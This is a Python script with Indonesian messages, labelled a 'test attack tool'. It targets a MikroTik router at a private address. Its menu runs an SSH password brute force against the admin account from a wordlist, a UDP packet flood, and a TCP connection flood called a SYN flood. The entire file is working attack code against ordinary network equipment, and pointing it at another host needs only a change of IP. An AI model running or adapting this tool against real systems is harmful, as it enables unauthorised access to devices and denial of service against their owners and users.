import paramiko
import socket
import random
import time
import threading


MIKROTIK_IP = "192.168.10.1"  
SSH_PORT = 22
USERNAME = "admin"
WORDLIST_FILE = "wordlist.txt"

# ================================
#  LOAD WORDLIST
# ================================
def load_wordlist(file_path):
    try:
        with open(file_path, "r") as f:
            return [line.strip() for line in f.readlines() if line.strip()]
    except FileNotFoundError:
        print(f"[!] Wordlist '{file_path}' tidak ditemukan!")
        return []


# ================================
#  BRUTE FORCE SSH
# ================================
def brute_force_ssh():
    print("\n🔥 MULAI BRUTE FORCE SSH...\n")

    wordlist = load_wordlist(WORDLIST_FILE)
    if not wordlist:
        print("[!] Wordlist kosong, brute force dibatalkan.")
        return

    for pwd in wordlist:
        try:
            print(f"[*] Coba password: {pwd}")
            ssh = paramiko.SSHClient()
            ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())

            ssh.connect(
                hostname=MIKROTIK_IP,
                port=SSH_PORT,
                username=USERNAME,
                password=pwd,
                timeout=2
            )

            print(f"\n🔥🔥 PASSWORD DITEMUKAN: {pwd} 🔥🔥\n")
            ssh.close()
            return

        except Exception:
            print(f"[x] Gagal login: {pwd}")

        time.sleep(0.2)  # supaya tidak overload router

    print("\n✓ Brute force selesai, tidak ada password cocok.\n")


# ================================
#  UDP FLOOD (DDoS)
# ================================
def udp_flood(duration=10):
    print("\n🔥 MULAI UDP FLOOD TEST...\n")
    timeout = time.time() + duration
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    attack_bytes = random._urandom(1024)

    while time.time() < timeout:
        sock.sendto(attack_bytes, (MIKROTIK_IP, 80))  # port 80/any
    print("\n✓ UDP Flood selesai.\n")


# ================================
#  TCP SYN FLOOD (DDoS)
# ================================
def syn_flood(duration=10):
    print("\n🔥 MULAI TCP SYN FLOOD...\n")
    timeout = time.time() + duration

    while time.time() < timeout:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.setblocking(0)
            s.connect_ex((MIKROTIK_IP, 80))
        except:
            pass

    print("\n✓ SYN Flood selesai.\n")


# ================================
#  MENU UTAMA
# ================================
def main():
    while True:
        print("\n===============================")
        print("  🔥 TEST ATTACK TOOL 🔥")
        print("===============================")
        print("1. Brute Force SSH (wordlist)")
        print("2. DDoS – UDP Flood (10 detik)")
        print("3. DDoS – TCP SYN Flood (10 detik)")
        print("4. Keluar")
        print("===============================")

        choice = input("Pilih: ").strip()

        if choice == "1":
            brute_force_ssh()
        elif choice == "2":
            udp_flood()
        elif choice == "3":
            syn_flood()
        elif choice == "4":
            print("Keluar...")
            break
        else:
            print("Pilihan tidak valid!")


if __name__ == "__main__":
    main()
